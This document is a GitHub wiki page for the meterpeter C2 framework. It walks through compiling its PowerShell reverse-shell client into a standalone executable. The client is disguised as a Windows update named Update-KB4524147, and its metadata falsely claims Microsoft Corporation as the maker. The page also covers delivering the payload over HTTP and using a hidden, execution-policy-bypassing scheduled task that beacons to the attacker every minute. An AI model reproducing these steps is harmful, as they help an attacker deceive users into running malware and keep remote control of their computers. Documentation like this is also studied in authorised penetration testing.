<br />

### Description
Project **[`meterpeter C2`](https://github.com/r00t-3xp10it/meterpeter)** comes equipped with **[`PS2EXE`](https://github.com/r00t-3xp10it/meterpeter/tree/master/PS2EXE)** (By: Ingo Karstein|MScholtes) that allows the attacker to '**compile**' the Client.ps1 created by the meterpeter C2 into an executable (.exe). But it will **not** try for any means to 'deliver' it. That task must be manually performed by the attacker. This WIKI also explains how to **auto-compile** the Client created by meterpeter C2, how to **manually** compile Client.ps1 (or any other PS scripts), how to migrate from binary.exe process to a stable connection, etc ..<br /><br />

### Why 'convert' the Client.ps1 to standalone executable?
From the perspective of pentesting, it is difficult to convince the target user to execute any type of script [ .ps1 | .bat | .py ]<br />
on is machines without looking suspicious, that's the reason why we tend to compile this kind of scripts into standalone executables. **[`PS2EXE`](https://github.com/r00t-3xp10it/meterpeter/tree/master/PS2EXE)** its not perfect .. Because it does not 'really compile' the powershell script, but ratter creates one **`C++`** program that's going to be 'compiled' with the help of **`.NET`** framework, This triggers all kind of issues working remotelly.<br /><br />

**Remark**<br />
- **`$env:TMP`** its the Client Default Working Directory (remote|local)<br />
- **[`PS2EXE`](https://github.com/r00t-3xp10it/meterpeter/tree/master/PS2EXE)** created standalone executable (**rat**) migth trigger issues working remotelly.<br />
- **[`meterpeter C2`](https://github.com/r00t-3xp10it/meterpeter)** **auto-compile** function its **'only'** available for Windows flavors (attacker system)<br />
- Its advice to **[`migrate`](https://github.com/r00t-3xp10it/meterpeter/wiki/meterpeter---client-standalone-executable#meterpeter---migrate-from-clientexe-to-a-stable-connection)** from **`Client.exe`** process as soon as possible, to prevent Client.exe possible malfunctions.<br /><br />

**Article Quick Jump List**<br />
- [meterpeter - Manually Compile Client](https://github.com/r00t-3xp10it/meterpeter/wiki/meterpeter---client-standalone-executable#ps2exe---manually-compile-client)<br />
- [meterpeter - Auto-Compile Function](https://github.com/r00t-3xp10it/meterpeter/wiki/meterpeter---client-standalone-executable#meterpeter---auto-compile-function)<br />
- [meterpeter - Migrate to a stable connection](https://github.com/r00t-3xp10it/meterpeter/wiki/meterpeter---client-standalone-executable#meterpeter---migrate-from-clientexe-to-a-stable-connection)<br />
- [meterpeter - Delete remote Task](https://github.com/r00t-3xp10it/meterpeter/wiki/meterpeter---client-standalone-executable#meterpeter---migrate-from-clientexe-to-a-stable-connection)<br /><br />

---

### PS2EXE - Manually Compile Client

  - **Description:** This section will explain how to use **`PS2EXE`** (By: Ingo Karstein|MScholtes) to 'convert' the Client.ps1 created by meterpeter C2 (or any other powershell scripts that you wish to test) into an standalone executable (social engineering).<br /><br />

1º - Use meterpeter C2 to create the **`Client.ps1`** reverse tcp shell.
![1](https://user-images.githubusercontent.com/23490060/88958012-bf52f100-d297-11ea-8f2a-ea8a4dba0d5e.png)<br /><br />

2º - Copy the created Client.ps1 (Update-KB4524147.ps1) to **`PS2EXE`** Folder.
![2](https://user-images.githubusercontent.com/23490060/88957024-28396980-d296-11ea-8bab-529c6ac08b10.png)<br /><br />

3º - Open Powershell terminal in **`PS2EXE`** directory.
![3](https://user-images.githubusercontent.com/23490060/88957534-e3620280-d296-11ea-8527-92500a383b77.png)<br /><br />

4º - Use ps2exe.ps1 to compile the Client<br />
```
.\ps2exe.ps1 -inputFile 'Update-KB4524147.ps1' -outputFile 'Update-KB4524147.exe' -iconFile 'meterpeter.ico' -title 'meterpeter binary file' -version '2.10.6' -description 'meterpeter binary file' -product 'meterpeter C2 Client' -company 'Microsoft Corporation' -copyright '©Microsoft Corporation. All Rights Reserved' -noConsole -noVisualStyles -noError
```
![4](https://user-images.githubusercontent.com/23490060/88957901-8dda2580-d297-11ea-8a61-ee7f941a3bad.png)<br /><br />

5º - Now this standalone executable can be **`manually`** deliver to target host.<br />
![two](https://user-images.githubusercontent.com/23490060/88995498-bc312280-d2e2-11ea-8517-1fef0715f1b0.png)<br /><br />

- **[Jump To Top](https://github.com/r00t-3xp10it/meterpeter/wiki/meterpeter---client-standalone-executable#description)**<br />

---

<br />

### meterpeter - Auto-Compile function

  - **Description:** ...<br /><br />

1º - edit **`meterpeter.ps1`** and change the next value to **`$True`**. (Dont forget to **save** the script)
![one](https://user-images.githubusercontent.com/23490060/88992917-72ddd480-d2dc-11ea-8db2-96d2ccdf6ccb.png)<br /><br />

2º - execute **`meterpeter.ps1`** to create both files (Client.ps1 and Client.exe)
![3](https://user-images.githubusercontent.com/23490060/88975948-15815d80-d2b3-11ea-86f5-6c579c39ec5e.png)<br /><br />

3º - meterpeter Auto-Compile function will **`zip`** the standalone executable for you.<br />
![att](https://user-images.githubusercontent.com/23490060/89054769-47e19800-d351-11ea-8298-d3545f490e89.png)<br /><br />

4º - Deliver Update-KB4524147.zip => `http://192.168.1.72:8083/Update-KB4524147.zip`
![att2](https://user-images.githubusercontent.com/23490060/89055564-7c098880-d352-11ea-9db0-fbd3271f5ef4.png)<br /><br />

5º - Execute Update-KB4524147.exe (**`remote`**) to recive the connection back on meterpeter C2 server.<br />
![7](https://user-images.githubusercontent.com/23490060/88976928-da802980-d2b4-11ea-98db-26a6b61e17f5.png)<br /><br />

- **[Jump To Top](https://github.com/r00t-3xp10it/meterpeter/wiki/meterpeter---client-standalone-executable#description)**<br />

---

<br />

### meterpeter - Migrate from Client.exe to a stable connection<br />

  - **Description:** ...<br />
    - **Remark:** **[`Schtasks.exe`](https://docs.microsoft.com/en-us/windows/win32/taskschd/schtasks)** in some systems its configurated to **NOT** run tasks under battery usage.<br />
![err](https://user-images.githubusercontent.com/23490060/88999706-3070c380-d2ed-11ea-88af-2567ef85967d.png)<br /><br />

1º - Use **`:meterpeter> upload`** to upload the Client.ps1 to remote $env:TMP directory.<br />
![1](https://user-images.githubusercontent.com/23490060/89056063-54ff8680-d353-11ea-9899-2bfedaf03ea4.png)<br /><br />

2º - Use **`:meterpeter:Adv:Task> create`** to create a task to exec our Client.ps1<br />
```
Syntax:

    - Input TaskName to create: BeaconHome (TaskName to be Created.)
    - Input Interval (in minuts): 1 (beacon Home with 1 minute of interval.)
    - Task Duration (from 1 TO 9 Hours): 1 (Remote Task duration.)
    - Input Command|Binary Path: powershell -exec Bypass -w 1 -File $env:TMP\Update-KB4524147.ps1 (execute command)
```
![2](https://user-images.githubusercontent.com/23490060/89056372-d3f4bf00-d353-11ea-8241-36d20e24cc15.png)




2º - **` - Upload Local File: Update-KB4524147.ps1`**<= upload Client.ps1 to TMP folder<br /><br />

3º - **`:meterpeter:Adv:Task> create`**<= Create a new remote task.<br />
4º - **` - Input TaskName to create: BeaconHome`** <= TaskName to be Created.<br />
5º - **` - Input Interval (in minuts): 1`** <= beacon Home with 1 minute of interval.<br />
6º - **` - Task Duration (from 1 TO 9 Hours): 1`** <= Remote Task duration.<br />
7º - **` - Input Command|Binary Path: powershell -exec Bypass -w 1 -File C:\Users\pedro\AppData\Local\Temp\Update-KB4524147.ps1`**<br /><br />

8º - **`:meterpeter> exit`** <= Exit meterpeter C2 and put it on Listenner Mode (use the same **`IP|Port|Obfuscation`**)<br />

- **[Jump To Top](https://github.com/r00t-3xp10it/meterpeter/wiki/meterpeter---client-standalone-executable#description)**<br />

---